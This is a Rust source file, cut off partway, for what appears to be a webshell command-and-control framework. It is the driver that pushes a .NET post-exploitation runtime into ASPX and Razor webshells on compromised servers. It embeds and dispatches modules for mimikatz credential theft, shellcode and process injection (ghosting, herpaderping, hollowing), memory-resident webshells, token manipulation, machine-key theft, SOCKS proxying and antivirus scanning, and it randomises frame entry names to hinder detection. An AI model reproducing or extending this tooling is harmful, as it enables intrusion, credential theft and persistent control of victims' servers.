//! WSNP v1 driver for the self-developed .NET Framework / ASP.NET runtime
//! (`assets/runtime/csharp/out/relay_core.dll` + per-module `relay_m_*.dll`).
//!
//! The generated ASPX/ASHX/ASMX/SOAP script is a tiny profile codec loader, mirroring
//! the JSP dynamic loader: runtime assemblies are sent on demand in the same `WSN1`
//! bootstrap frame format as the Java driver (magic, u32 BE entry count, then per entry
//! u32 BE nameLen + name + u32 BE codeLen + code) merged with the first JSON request that
//! needs them. Each entry carries gzip(assembly), so bootstrap data is compressed on the
//! wire even when the C2 profile chain has no gzip step.
//!
//! - `relay_core.dll` (dispatcher only) is sent on the first request of a session (or
//!   after an AppDomain recycle); a bare ping needs nothing else.
//! - Each runtime module has its own `relay_m_<module>.dll`, sent only on the first call
//!   to that module. Post-ex modules additionally need `relay_common.dll` once.

use std::collections::HashSet;
use std::io::Write;
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::{Mutex, OnceLock};

use flate2::write::GzEncoder;
use flate2::Compression;
use serde_json::{json, Value};

use ws_core::encoding::{b64_decode, decode_text};
use ws_core::{Result, WsError};

use crate::operation::{BasicInfo, FileEntry, Operation, OperationResult};
use crate::traits::{RuntimeDriver, ShellClient};
use crate::wsnp::{canonical_module_name, normalize_module_args};

fn gz_dll(dll: &[u8]) -> Vec<u8> {
    let mut gz = GzEncoder::new(Vec::new(), Compression::best());
    gz.write_all(dll).expect("gzip csharp assembly");
    gz.finish().expect("finish gzip csharp assembly")
}

/// Which embedded .NET runtime flavor a driver serves.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Default)]
pub enum DotnetFlavor {
    /// .NET Framework (ASPX/ASHX/ASMX/SOAP payloads, `assets/runtime/csharp/out`).
    #[default]
    NetFramework,
    /// .NET Core / ASP.NET Core (.cshtml Razor payloads, `assets/runtime/netcore/out`).
    NetCore,
}

/// Per-family .NET runtime plugin bundle: runtime artifacts, module -> artifact
/// dependencies and the `ws_family` descriptor wiring. Core only dispatches by flavor;
/// all family-specific data lives behind this plugin object.
trait DotnetRuntimePlugin: Send + Sync {
    fn family(&self) -> ws_family::FamilyId;
    fn artifact_gz(&self, id: &str) -> Option<&'static [u8]>;
    fn module_artifacts(&self, module: &str) -> &'static [&'static str];
}

struct NetFrameworkRuntime;
struct NetCoreRuntime;

impl DotnetRuntimePlugin for NetFrameworkRuntime {
    fn family(&self) -> ws_family::FamilyId {
        ws_family::FamilyId::CSharp
    }
    fn artifact_gz(&self, id: &str) -> Option<&'static [u8]> {
        artifact_gz_framework(id)
    }
    fn module_artifacts(&self, module: &str) -> &'static [&'static str] {
        module_artifacts_framework(module)
    }
}

impl DotnetRuntimePlugin for NetCoreRuntime {
    fn family(&self) -> ws_family::FamilyId {
        ws_family::FamilyId::NetCore
    }
    fn artifact_gz(&self, id: &str) -> Option<&'static [u8]> {
        artifact_gz_netcore(id)
    }
    fn module_artifacts(&self, module: &str) -> &'static [&'static str] {
        module_artifacts_netcore(module)
    }
}

fn runtime_plugin(flavor: DotnetFlavor) -> &'static dyn DotnetRuntimePlugin {
    match flavor {
        DotnetFlavor::NetFramework => &NetFrameworkRuntime,
        DotnetFlavor::NetCore => &NetCoreRuntime,
    }
}

fn family_id(flavor: DotnetFlavor) -> ws_family::FamilyId {
    runtime_plugin(flavor).family()
}

/// Return cached gzip bytes for a runtime artifact id (`core`, `common`, `m_<module>`).
fn artifact_gz(flavor: DotnetFlavor, id: &str) -> Option<&'static [u8]> {
    runtime_plugin(flavor).artifact_gz(id)
}

/// All .NET Framework runtime artifact ids (core/common/modules).
const FRAMEWORK_ARTIFACT_IDS: &[&str] = &[
    "core",
    "common",
    "m_avscan",
    "m_bof",
    "m_cmdexec",
    "m_database",
    "m_enumdatabaseconn",
    "m_evalcode",
    "m_fileman",
    "m_ghostwebshell",
    "m_http_proxy",
    "m_info",
    "m_interactive_shell",
    "m_kingdee",
    "m_machinekey",
    "m_memoryspider",
    "m_memshell",
    "m_mimikatz",
    "m_peexec",
    "m_policyprobe",
    "m_portscan",
    "m_presets",
    "m_process_inject",
    "m_reflective_dll",
    "m_screen",
    "m_sharpweb",
    "m_shellcode",
    "m_socks5",
    "m_taskmanager",
    "m_tcp_proxy",
    "m_tokenmanager",
    "m_zip",
];

/// Gzip-compressed bytes for a .NET Framework runtime artifact id.
pub(crate) fn framework_artifact_gz(id: &str) -> Option<&'static [u8]> {
    artifact_gz_framework(id)
}

/// Resolve a frame entry's gzip payload back to its runtime artifact id.
pub(crate) fn framework_artifact_id_from_gz(gz: &[u8]) -> Option<&'static str> {
    FRAMEWORK_ARTIFACT_IDS
        .iter()
        .copied()
        .find(|id| artifact_gz_framework(id) == Some(gz))
}

fn artifact_gz_netcore(id: &str) -> Option<&'static [u8]> {
    match id {
        "core" => {
            static CACHE: OnceLock<Vec<u8>> = OnceLock::new();
            Some(CACHE.get_or_init(|| {
                gz_dll(include_bytes!(
                    "../../../assets/runtime/netcore/out/relay_core.dll"
                ))
            }))
        }
        "common" => {
            static CACHE: OnceLock<Vec<u8>> = OnceLock::new();
            Some(CACHE.get_or_init(|| {
                gz_dll(include_bytes!(
                    "../../../assets/runtime/netcore/out/relay_common.dll"
                ))
            }))
        }
        "m_info" => {
            static CACHE: OnceLock<Vec<u8>> = OnceLock::new();
            Some(CACHE.get_or_init(|| {
                gz_dll(include_bytes!(
                    "../../../assets/runtime/netcore/out/relay_m_info.dll"
                ))
            }))
        }
        "m_cmdexec" => {
            static CACHE: OnceLock<Vec<u8>> = OnceLock::new();
            Some(CACHE.get_or_init(|| {
                gz_dll(include_bytes!(
                    "../../../assets/runtime/netcore/out/relay_m_cmdexec.dll"
                ))
            }))
        }
        "m_fileman" => {
            static CACHE: OnceLock<Vec<u8>> = OnceLock::new();
            Some(CACHE.get_or_init(|| {
                gz_dll(include_bytes!(
                    "../../../assets/runtime/netcore/out/relay_m_fileman.dll"
                ))
            }))
        }
        "m_taskmanager" => {
            static CACHE: OnceLock<Vec<u8>> = OnceLock::new();
            Some(CACHE.get_or_init(|| {
                gz_dll(include_bytes!(
                    "../../../assets/runtime/netcore/out/relay_m_taskmanager.dll"
                ))
            }))
        }
        "m_interactive_shell" => {
            static CACHE: OnceLock<Vec<u8>> = OnceLock::new();
            Some(CACHE.get_or_init(|| {
                gz_dll(include_bytes!(
                    "../../../assets/runtime/netcore/out/relay_m_interactive_shell.dll"
                ))
            }))
        }
        "m_tcp_proxy" => {
            static CACHE: OnceLock<Vec<u8>> = OnceLock::new();
            Some(CACHE.get_or_init(|| {
                gz_dll(include_bytes!(
                    "../../../assets/runtime/netcore/out/relay_m_tcp_proxy.dll"
                ))
            }))
        }
        "m_socks5" => {
            static CACHE: OnceLock<Vec<u8>> = OnceLock::new();
            Some(CACHE.get_or_init(|| {
                gz_dll(include_bytes!(
                    "../../../assets/runtime/netcore/out/relay_m_socks5.dll"
                ))
            }))
        }
        "m_http_proxy" => {
            static CACHE: OnceLock<Vec<u8>> = OnceLock::new();
            Some(CACHE.get_or_init(|| {
                gz_dll(include_bytes!(
                    "../../../assets/runtime/netcore/out/relay_m_http_proxy.dll"
                ))
            }))
        }
        "m_zip" => {
            static CACHE: OnceLock<Vec<u8>> = OnceLock::new();
            Some(CACHE.get_or_init(|| {
                gz_dll(include_bytes!(
                    "../../../assets/runtime/netcore/out/relay_m_zip.dll"
                ))
            }))
        }
        "m_database" => {
            static CACHE: OnceLock<Vec<u8>> = OnceLock::new();
            Some(CACHE.get_or_init(|| {
                gz_dll(include_bytes!(
                    "../../../assets/runtime/netcore/out/relay_m_database.dll"
                ))
            }))
        }
        "m_portscan" => {
            static CACHE: OnceLock<Vec<u8>> = OnceLock::new();
            Some(CACHE.get_or_init(|| {
                gz_dll(include_bytes!(
                    "../../../assets/runtime/netcore/out/relay_m_portscan.dll"
                ))
            }))
        }
        "m_avscan" => {
            static CACHE: OnceLock<Vec<u8>> = OnceLock::new();
            Some(CACHE.get_or_init(|| {
                gz_dll(include_bytes!(
                    "../../../assets/runtime/netcore/out/relay_m_avscan.dll"
                ))
            }))
        }
        "m_peexec" => {
            static CACHE: OnceLock<Vec<u8>> = OnceLock::new();
            Some(CACHE.get_or_init(|| {
                gz_dll(include_bytes!(
                    "../../../assets/runtime/netcore/out/relay_m_peexec.dll"
                ))
            }))
        }
        "m_memoryspider" => {
            static CACHE: OnceLock<Vec<u8>> = OnceLock::new();
            Some(CACHE.get_or_init(|| {
                gz_dll(include_bytes!(
                    "../../../assets/runtime/netcore/out/relay_m_memoryspider.dll"
                ))
            }))
        }
        "m_bof" => {
            static CACHE: OnceLock<Vec<u8>> = OnceLock::new();
            Some(CACHE.get_or_init(|| {
                gz_dll(include_bytes!(
                    "../../../assets/runtime/netcore/out/relay_m_bof.dll"
                ))
            }))
        }
        "m_reflective_dll" => {
            static CACHE: OnceLock<Vec<u8>> = OnceLock::new();
            Some(CACHE.get_or_init(|| {
                gz_dll(include_bytes!(
                    "../../../assets/runtime/netcore/out/relay_m_reflective_dll.dll"
                ))
            }))
        }
        "m_shellcode" => {
            static CACHE: OnceLock<Vec<u8>> = OnceLock::new();
            Some(CACHE.get_or_init(|| {
                gz_dll(include_bytes!(
                    "../../../assets/runtime/netcore/out/relay_m_shellcode.dll"
                ))
            }))
        }
        "m_tokenmanager" => {
            static CACHE: OnceLock<Vec<u8>> = OnceLock::new();
            Some(CACHE.get_or_init(|| {
                gz_dll(include_bytes!(
                    "../../../assets/runtime/netcore/out/relay_m_tokenmanager.dll"
                ))
            }))
        }
        "m_process_inject" => {
            static CACHE: OnceLock<Vec<u8>> = OnceLock::new();
            Some(CACHE.get_or_init(|| {
                gz_dll(include_bytes!(
                    "../../../assets/runtime/netcore/out/relay_m_process_inject.dll"
                ))
            }))
        }
        "m_sharpweb" => {
            static CACHE: OnceLock<Vec<u8>> = OnceLock::new();
            Some(CACHE.get_or_init(|| {
                gz_dll(include_bytes!(
                    "../../../assets/runtime/netcore/out/relay_m_sharpweb.dll"
                ))
            }))
        }
        "m_mimikatz" => {
            static CACHE: OnceLock<Vec<u8>> = OnceLock::new();
            Some(CACHE.get_or_init(|| {
                gz_dll(include_bytes!(
                    "../../../assets/runtime/netcore/out/relay_m_mimikatz.dll"
                ))
            }))
        }
        "m_policyprobe" => {
            static CACHE: OnceLock<Vec<u8>> = OnceLock::new();
            Some(CACHE.get_or_init(|| {
                gz_dll(include_bytes!(
                    "../../../assets/runtime/netcore/out/relay_m_policyprobe.dll"
                ))
            }))
        }
        "m_presets" => {
            static CACHE: OnceLock<Vec<u8>> = OnceLock::new();
            Some(CACHE.get_or_init(|| {
                gz_dll(include_bytes!(
                    "../../../assets/runtime/netcore/out/relay_m_presets.dll"
                ))
            }))
        }
        _ => None,
    }
}

fn artifact_gz_framework(id: &str) -> Option<&'static [u8]> {
    match id {
        "core" => {
            static CACHE: OnceLock<Vec<u8>> = OnceLock::new();
            Some(CACHE.get_or_init(|| {
                gz_dll(include_bytes!(
                    "../../../assets/runtime/csharp/out/relay_core.dll"
                ))
            }))
        }
        "common" => {
            static CACHE: OnceLock<Vec<u8>> = OnceLock::new();
            Some(CACHE.get_or_init(|| {
                gz_dll(include_bytes!(
                    "../../../assets/runtime/csharp/out/relay_common.dll"
                ))
            }))
        }
        "m_info" => {
            static CACHE: OnceLock<Vec<u8>> = OnceLock::new();
            Some(CACHE.get_or_init(|| {
                gz_dll(include_bytes!(
                    "../../../assets/runtime/csharp/out/relay_m_info.dll"
                ))
            }))
        }
        "m_cmdexec" => {
            static CACHE: OnceLock<Vec<u8>> = OnceLock::new();
            Some(CACHE.get_or_init(|| {
                gz_dll(include_bytes!(
                    "../../../assets/runtime/csharp/out/relay_m_cmdexec.dll"
                ))
            }))
        }
        "m_fileman" => {
            static CACHE: OnceLock<Vec<u8>> = OnceLock::new();
            Some(CACHE.get_or_init(|| {
                gz_dll(include_bytes!(
                    "../../../assets/runtime/csharp/out/relay_m_fileman.dll"
                ))
            }))
        }
        "m_taskmanager" => {
            static CACHE: OnceLock<Vec<u8>> = OnceLock::new();
            Some(CACHE.get_or_init(|| {
                gz_dll(include_bytes!(
                    "../../../assets/runtime/csharp/out/relay_m_taskmanager.dll"
                ))
            }))
        }
        "m_interactive_shell" => {
            static CACHE: OnceLock<Vec<u8>> = OnceLock::new();
            Some(CACHE.get_or_init(|| {
                gz_dll(include_bytes!(
                    "../../../assets/runtime/csharp/out/relay_m_interactive_shell.dll"
                ))
            }))
        }
        "m_tcp_proxy" => {
            static CACHE: OnceLock<Vec<u8>> = OnceLock::new();
            Some(CACHE.get_or_init(|| {
                gz_dll(include_bytes!(
                    "../../../assets/runtime/csharp/out/relay_m_tcp_proxy.dll"
                ))
            }))
        }
        "m_zip" => {
            static CACHE: OnceLock<Vec<u8>> = OnceLock::new();
            Some(CACHE.get_or_init(|| {
                gz_dll(include_bytes!(
                    "../../../assets/runtime/csharp/out/relay_m_zip.dll"
                ))
            }))
        }
        "m_database" => {
            static CACHE: OnceLock<Vec<u8>> = OnceLock::new();
            Some(CACHE.get_or_init(|| {
                gz_dll(include_bytes!(
                    "../../../assets/runtime/csharp/out/relay_m_database.dll"
                ))
            }))
        }
        "m_portscan" => {
            static CACHE: OnceLock<Vec<u8>> = OnceLock::new();
            Some(CACHE.get_or_init(|| {
                gz_dll(include_bytes!(
                    "../../../assets/runtime/csharp/out/relay_m_portscan.dll"
                ))
            }))
        }
        "m_avscan" => {
            static CACHE: OnceLock<Vec<u8>> = OnceLock::new();
            Some(CACHE.get_or_init(|| {
                gz_dll(include_bytes!(
                    "../../../assets/runtime/csharp/out/relay_m_avscan.dll"
                ))
            }))
        }
        "m_peexec" => {
            static CACHE: OnceLock<Vec<u8>> = OnceLock::new();
            Some(CACHE.get_or_init(|| {
                gz_dll(include_bytes!(
                    "../../../assets/runtime/csharp/out/relay_m_peexec.dll"
                ))
            }))
        }
        "m_socks5" => {
            static CACHE: OnceLock<Vec<u8>> = OnceLock::new();
            Some(CACHE.get_or_init(|| {
                gz_dll(include_bytes!(
                    "../../../assets/runtime/csharp/out/relay_m_socks5.dll"
                ))
            }))
        }
        "m_http_proxy" => {
            static CACHE: OnceLock<Vec<u8>> = OnceLock::new();
            Some(CACHE.get_or_init(|| {
                gz_dll(include_bytes!(
                    "../../../assets/runtime/csharp/out/relay_m_http_proxy.dll"
                ))
            }))
        }
        "m_screen" => {
            static CACHE: OnceLock<Vec<u8>> = OnceLock::new();
            Some(CACHE.get_or_init(|| {
                gz_dll(include_bytes!(
                    "../../../assets/runtime/csharp/out/relay_m_screen.dll"
                ))
            }))
        }
        "m_tokenmanager" => {
            static CACHE: OnceLock<Vec<u8>> = OnceLock::new();
            Some(CACHE.get_or_init(|| {
                gz_dll(include_bytes!(
                    "../../../assets/runtime/csharp/out/relay_m_tokenmanager.dll"
                ))
            }))
        }
        "m_shellcode" => {
            static CACHE: OnceLock<Vec<u8>> = OnceLock::new();
            Some(CACHE.get_or_init(|| {
                gz_dll(include_bytes!(
                    "../../../assets/runtime/csharp/out/relay_m_shellcode.dll"
                ))
            }))
        }
        "m_bof" => {
            static CACHE: OnceLock<Vec<u8>> = OnceLock::new();
            Some(CACHE.get_or_init(|| {
                gz_dll(include_bytes!(
                    "../../../assets/runtime/csharp/out/relay_m_bof.dll"
                ))
            }))
        }
        "m_reflective_dll" => {
            static CACHE: OnceLock<Vec<u8>> = OnceLock::new();
            Some(CACHE.get_or_init(|| {
                gz_dll(include_bytes!(
                    "../../../assets/runtime/csharp/out/relay_m_reflective_dll.dll"
                ))
            }))
        }
        "m_memoryspider" => {
            static CACHE: OnceLock<Vec<u8>> = OnceLock::new();
            Some(CACHE.get_or_init(|| {
                gz_dll(include_bytes!(
                    "../../../assets/runtime/csharp/out/relay_m_memoryspider.dll"
                ))
            }))
        }
        "m_evalcode" => {
            static CACHE: OnceLock<Vec<u8>> = OnceLock::new();
            Some(CACHE.get_or_init(|| {
                gz_dll(include_bytes!(
                    "../../../assets/runtime/csharp/out/relay_m_evalcode.dll"
                ))
            }))
        }
        "m_policyprobe" => {
            static CACHE: OnceLock<Vec<u8>> = OnceLock::new();
            Some(CACHE.get_or_init(|| {
                gz_dll(include_bytes!(
                    "../../../assets/runtime/csharp/out/relay_m_policyprobe.dll"
                ))
            }))
        }
        "m_machinekey" => {
            static CACHE: OnceLock<Vec<u8>> = OnceLock::new();
            Some(CACHE.get_or_init(|| {
                gz_dll(include_bytes!(
                    "../../../assets/runtime/csharp/out/relay_m_machinekey.dll"
                ))
            }))
        }
        "m_enumdatabaseconn" => {
            static CACHE: OnceLock<Vec<u8>> = OnceLock::new();
            Some(CACHE.get_or_init(|| {
                gz_dll(include_bytes!(
                    "../../../assets/runtime/csharp/out/relay_m_enumdatabaseconn.dll"
                ))
            }))
        }
        "m_kingdee" => {
            static CACHE: OnceLock<Vec<u8>> = OnceLock::new();
            Some(CACHE.get_or_init(|| {
                gz_dll(include_bytes!(
                    "../../../assets/runtime/csharp/out/relay_m_kingdee.dll"
                ))
            }))
        }
        "m_sharpweb" => {
            static CACHE: OnceLock<Vec<u8>> = OnceLock::new();
            Some(CACHE.get_or_init(|| {
                gz_dll(include_bytes!(
                    "../../../assets/runtime/csharp/out/relay_m_sharpweb.dll"
                ))
            }))
        }
        "m_ghostwebshell" => {
            static CACHE: OnceLock<Vec<u8>> = OnceLock::new();
            Some(CACHE.get_or_init(|| {
                gz_dll(include_bytes!(
                    "../../../assets/runtime/csharp/out/relay_m_ghostwebshell.dll"
                ))
            }))
        }
        "m_mimikatz" => {
            static CACHE: OnceLock<Vec<u8>> = OnceLock::new();
            Some(CACHE.get_or_init(|| {
                gz_dll(include_bytes!(
                    "../../../assets/runtime/csharp/out/relay_m_mimikatz.dll"
                ))
            }))
        }
        "m_memshell" => {
            static CACHE: OnceLock<Vec<u8>> = OnceLock::new();
            Some(CACHE.get_or_init(|| {
                gz_dll(include_bytes!(
                    "../../../assets/runtime/csharp/out/relay_m_memshell.dll"
                ))
            }))
        }
        "m_process_inject" => {
            static CACHE: OnceLock<Vec<u8>> = OnceLock::new();
            Some(CACHE.get_or_init(|| {
                gz_dll(include_bytes!(
                    "../../../assets/runtime/csharp/out/relay_m_process_inject.dll"
                ))
            }))
        }
        "m_presets" => {
            static CACHE: OnceLock<Vec<u8>> = OnceLock::new();
            Some(CACHE.get_or_init(|| {
                gz_dll(include_bytes!(
                    "../../../assets/runtime/csharp/out/relay_m_presets.dll"
                ))
            }))
        }
        _ => None,
    }
}

/// Runtime artifacts required by a canonical module name (dependency first).
fn module_artifacts(flavor: DotnetFlavor, module: &str) -> &'static [&'static str] {
    runtime_plugin(flavor).module_artifacts(module)
}

fn module_artifacts_netcore(module: &str) -> &'static [&'static str] {
    match module {
        "info" => &["m_info"],
        "cmdexec" => &["m_cmdexec"],
        "fileman" => &["m_fileman"],
        "taskmanager" => &["m_taskmanager"],
        "interactive_shell" => &["m_interactive_shell"],
        "tcp_proxy" => &["m_tcp_proxy"],
        "zip" => &["m_zip"],
        "database" => &["m_database"],
        "portscan" => &["m_portscan"],
        "avscan" => &["m_avscan"],
        "peexec" => &["m_peexec"],
        "socks5" => &["m_socks5"],
        "http_proxy" => &["m_http_proxy"],
        "memoryspider" => &["m_memoryspider"],
        "bof" => &["common", "m_bof"],
        "reflective_dll" => &["common", "m_reflective_dll"],
        "shellcode" => &["common", "m_shellcode"],
        "tokenmanager" => &["common", "m_tokenmanager"],
        "process_inject" => &["common", "m_process_inject"],
        "sharpweb" => &["common", "m_sharpweb"],
        "mimikatz" => &["common", "m_mimikatz"],
        "policyprobe" => &["common", "m_policyprobe"],
        "presets" => &["common", "m_presets"],
        _ => &[],
    }
}

fn module_artifacts_framework(module: &str) -> &'static [&'static str] {
    match module {
        "info" => &["m_info"],
        "cmdexec" => &["m_cmdexec"],
        "fileman" => &["m_fileman"],
        "taskmanager" => &["m_taskmanager"],
        "interactive_shell" => &["m_interactive_shell"],
        "tcp_proxy" => &["m_tcp_proxy"],
        "zip" => &["m_zip"],
        "database" => &["m_database"],
        "portscan" => &["m_portscan"],
        "avscan" => &["m_avscan"],
        "peexec" => &["m_peexec"],
        "screen" => &["m_screen"],
        "socks5" => &["m_socks5"],
        "http_proxy" => &["m_http_proxy"],
        "tokenmanager" => &["common", "m_tokenmanager"],
        "shellcode" => &["common", "m_shellcode"],
        "bof" => &["m_bof"],
        "reflective_dll" => &["common", "m_reflective_dll"],
        "memoryspider" => &["m_memoryspider"],
        "evalcode" => &["m_evalcode"],
        "policyprobe" => &["m_policyprobe"],
        "machinekey" => &["m_machinekey"],
        "enumdatabaseconn" => &["m_enumdatabaseconn"],
        "kingdee" => &["m_kingdee"],
        "sharpweb" => &["common", "m_sharpweb"],
        "memshell" => &["m_memshell"],
        "ghostwebshell" => &["common", "m_ghostwebshell"],
        "mimikatz" => &["common", "m_mimikatz"],
        "process_inject" => &["common", "m_process_inject"],
        "presets" => &["common", "m_presets"],
        _ => &[],
    }
}

/// Build a bootstrap frame (bind-key-derived magic, entry count, empty entry names,
/// gzip-compressed assemblies) followed by the JSON payload.
fn build_frame(
    flavor: DotnetFlavor,
    magic: [u8; 4],
    include_core: bool,
    artifact_ids: &[&'static str],
    payload: &[u8],
) -> Vec<u8> {
    let mut entries: Vec<(&[u8], &[u8])> = Vec::with_capacity(1 + artifact_ids.len());
    if include_core {
        if let Some(code) = artifact_gz(flavor, "core") {
            entries.push((b"", code));
        }
    }
    for id in artifact_ids {
        if let Some(code) = artifact_gz(flavor, id) {
            entries.push((b"", code));
        }
    }
    let total_code: usize = entries.iter().map(|(_, c)| c.len()).sum();
    let mut frame = Vec::with_capacity(12 + entries.len() * 16 + total_code + payload.len());
    frame.extend_from_slice(&magic);
    frame.extend_from_slice(&(entries.len() as u32).to_be_bytes());
    let mut seed = u32::from_be_bytes(magic) ^ 0x9e37_79b9;
    for (_name, code) in &entries {
        seed ^= seed << 13;
        seed ^= seed >> 17;
        seed ^= seed << 5;
        let name_len = 1 + (seed as usize % 7);
        let mut name = Vec::with_capacity(name_len);
        for _ in 0..name_len {
            seed ^= seed << 13;
            seed ^= seed >> 17;
            seed ^= seed << 5;
            name.push((seed >> 16) as u8);
        }
        frame.extend_from_slice(&(name.len() as u32).to_be_bytes());
        frame.extend_from_slice(&name);
        frame.extend_from_slice(&(code.len() as u32).to_be_bytes());
        frame.extend_from_slice(code);
    }
    frame.extend_from_slice(payload);
    frame
}

/// Dotnet WSNP v1 driver: every call is a single JSON frame round-trip.
#[derive(Default)]
pub struct DotnetWsDriver {
    flavor: DotnetFlavor,
    bootstrapped: AtomicBool,
    loaded: Mutex<HashSet<String>>,
}

impl DotnetWsDriver {
    /// Driver for .NET Framework (ASPX/ASHX/ASMX/SOAP) payloads.
    pub fn new() -> Self {
        Self::with_flavor(DotnetFlavor::NetFramework)
    }

    /// Driver for .NET Core / ASP.NET Core (.cshtml) payloads.
    pub fn netcore() -> Self {
        Self::with_flavor(DotnetFlavor::NetCore)
    }

    pub fn with_flavor(flavor: DotnetFlavor) -> Self {
        Self {
            flavor,
            bootstrapped: AtomicBool::new(false),
            loaded: Mutex::new(HashSet::new()),
        }
    }

    pub fn flavor(&self) -> DotnetFlavor {
        self.flavor
    }

    pub fn supports_module(module: &str) -> bool {
        Self::supports_module_for(DotnetFlavor::NetFramework, module)
    }

    pub fn supports_module_for(flavor: DotnetFlavor, module: &str) -> bool {
        let raw = dotnet_module_name(module);
        if raw == "peexec" {
            return true;
        }
        let name = canonical_module_name(raw);
        ws_family::family(family_id(flavor)).supports_module(name)
    }

    /// Ordered list of runtime modules implemented by a flavor (from the family
    /// registry, so UI / MCP / runtime share one source of truth).
    pub fn modules_for(flavor: DotnetFlavor) -> &'static [&'static str] {
        ws_family::family(family_id(flavor)).runtime_modules
    }

    async fn send_json(
        &self,
        client: &ShellClient,
        req: &Value,
        allow_retry: bool,
        module: &str,
    ) -> Result<Value> {
        let payload = serde_json::to_vec(req)?;
        let magic =
            ws_traffic::payload_frame_magic(&client.codec.effective_bind_key(&client.codec_ctx));
        let need_core = !self.bootstrapped.load(Ordering::Relaxed);
        let required = module_artifacts(self.flavor, module);
        let mut missing: Vec<&'static str> = Vec::new();
        {
            let loaded = self.loaded.lock().unwrap_or_else(|e| e.into_inner());
            for id in required {
                if !loaded.contains(*id) {
                    missing.push(*id);
                }
            }
        }
        let send = |data: Vec<u8>, retry: bool| async move {
            if retry {
                client.roundtrip(&data).await
            } else {
                client.roundtrip_once(&data).await
            }
        };
        let mut sent_core = false;
        let mut sent_ids: Vec<&'static str> = Vec::new();
        let mut response = if need_core || !missing.is_empty() {
            sent_core = need_core;
            sent_ids = missing;
            send(
                build_frame(self.flavor, magic, need_core, &sent_ids, &payload),
                allow_retry,
            )
            .await?
        } else {
            send(payload.clone(), allow_retry).await?
        };
        if response.is_empty() && !sent_core {
            // AppDomain recycled or runtime not loaded yet: reset state and send a full
            // bootstrap carrying the core plus all artifacts required by this request.
            self.bootstrapped.store(false, Ordering::Relaxed);
            if let Ok(mut loaded) = self.loaded.lock() {
                loaded.clear();
            }
            sent_core = true;
            sent_ids = required.to_vec();
            response = send(
                build_frame(self.flavor, magic, true, &sent_ids, &payload),
                false,
            )
            .await?;
        }
        if response.is_empty() && allow_retry && sent_core {
            response = send(
                build_frame(self.flavor, magic, sent_core, &sent_ids, &payload),
                false,
            )
            .await?;
        }
        if response.is_empty() {
            return Err(WsError::Session(
                "empty dotnet runtime response (payload not compiled, ASP.NET error page, or runtime load failed)"
                    .to_string(),
            ));
        }
        let parsed: Value = serde_json::from_slice(&response)
            .map_err(|e| WsError::Session(format!("invalid dotnet runtime response: {e}")))?;
        if is_ok(&parsed) {
            self.bootstrapped.store(true, Ordering::Relaxed);
            if let Ok(mut loaded) = self.loaded.lock() {
                for id in &sent_ids {
                    loaded.insert((*id).to_string());
                }
            }
        }
        Ok(parsed)
    }

    async fn ping(&self, client: &ShellClient) -> Result<Value> {
        let resp = self
            .send_json(client, &json!({"v":1,"id":"ping","op":"ping"}), true, "")
            .await?;
        if is_ok(&resp) {
            Ok(resp.get("data").cloned().unwrap_or(Value::Null))
        } else {
            Err(resp_error(&resp))
        }
    }

    async fn call(
        &self,
        client: &ShellClient,
        id: &str,
        module: &str,
        method: &str,
        args: Value,
    ) -> Result<Value> {
        let raw_module = dotnet_module_name(module);
        if !Self::supports_module_for(self.flavor, raw_module) {
            let available = Self::modules_for(self.flavor).join(", ");
            return Err(WsError::NotFound(format!(
                "dotnet runtime does not implement module: {raw_module} (available: {available})"
            )));
        }
        let (module, method) = if raw_module == "peexec" {
            let m = match method.to_ascii_lowercase().as_str() {
                "" | "handle" | "execute" | "inject" | "run" => "execute",
                _ => method,
            };
            ("peexec", m)
        } else {
            let (proto, m) = crate::wsnp::normalize_module_call(raw_module, method);
            (canonical_module_name(proto), m)
        };
        let args = normalize_module_args(module, args);
        let allow_retry = !(module == "cmdexec" && method.eq_ignore_ascii_case("exec"));
        let req = json!({
            "v": 1,
            "id": id,
            "op": "call",
            "module": crate::wsnp::wire_module_id(module),
            "method": method,
            "args": args,
        });
        let resp = self.send_json(client, &req, allow_retry, module).await?;
        if is_ok(&resp) {
            Ok(resp.get("data").cloned().unwrap_or(Value::Null))
        } else {
            Err(resp_error(&resp))
        }
    }
}

fn is_ok(resp: &Value) -> bool {
    resp.get("ok").and_then(|v| v.as_bool()) == Some(true)
}

/// Map backend-facing module aliases to the .NET runtime's canonical module names.
/// The Java `coderunner` module is implemented natively in the .NET runtime as `evalcode`.
fn dotnet_module_name(module: &str) -> &str {
    match module {
        "coderunner" => "evalcode",
        // The .NET runtime ships its own managed-assembly `peexec`; do not fold it
        // into Java's `reflective_dll` alias.
        "peexec" => "peexec",
        // Preserve Glutton process-injection aliases so normalize_module_call can
        // select their default method (ghost / herpaderp / hollow / scrunner / inline).
        "process_ghost"
        | "process_ghosting"
        | "pe_ghost"
        | "execute_pe_ghost"
        | "process_herpaderp"
        | "process_herpaderping"
        | "herpaderp"
        | "pe_transacted"
        | "execute_pe_transacted"
        | "process_hollow"
        | "process_hollowing"
        | "hollow"
        | "execute_pe_hollow"
        | "scrunner"
        | "inline_sc"
        | "inline_scrunner"
        | "execute_inline_sc" => module,
        other => canonical_module_name(other),
    }
}

fn resp_error(resp: &Value) -> WsError {
    let code = resp
        .get("code")
        .and_then(|v| v.as_str())
        .unwrap_or("UNKNOWN");
    let err = resp.get("err").and_then(|v| v.as_str()).unwrap_or("");
    WsError::Session(format!("dotnet runtime error {code}: {err}"))
}

fn decode_cmd_output(client: &ShellClient, data: &Value) -> String {
    for key in ["outputBase64", "outputBytes"] {
        if let Some(b64) = data
            .get(key)
            .and_then(Value::as_str)
            .filter(|s| !s.is_empty())
        {
            if let Ok(bytes) = b64_decode(b64) {
                return decode_text(&bytes, client.profile.encoding);
            }
        }
    }
    data.get("stdout")
        .and_then(|v| v.as_str())
        .unwrap_or("")
        .to_string()
}

fn basics_from_ping(data: &Value) -> BasicInfo {
    let s = |k: &str| {
        data.get(k)
            .and_then(|v| v.as_str())
            .unwrap_or("")
            .to_string()
    };
    BasicInfo {
        os: s("os"),
        user: s("user"),
        arch: s("arch"),
        hostname: s("hostname"),
    }
}

pub(crate) fn parse_file_entries(data: &Value) -> Vec<FileEntry> {
    let mut entries = Vec::new();
    if let Some(arr) = data.get("entries").and_then(|v| v.as_array()) {
        for e in arr {
            let modified_at = e.get("modifiedAt").and_then(|v| v.as_i64()).or_else(|| {
                e.get("modifiedAt")
                    .and_then(|v| v.as_str())
                    .and_then(|s| s.parse::<i64>().ok())
            });
            let modified = e
                .get("lastModified")
                .and_then(|v| v.as_str())
                .filter(|s| !s.trim().is_empty())
                .map(str::to_string);
            let permission = e
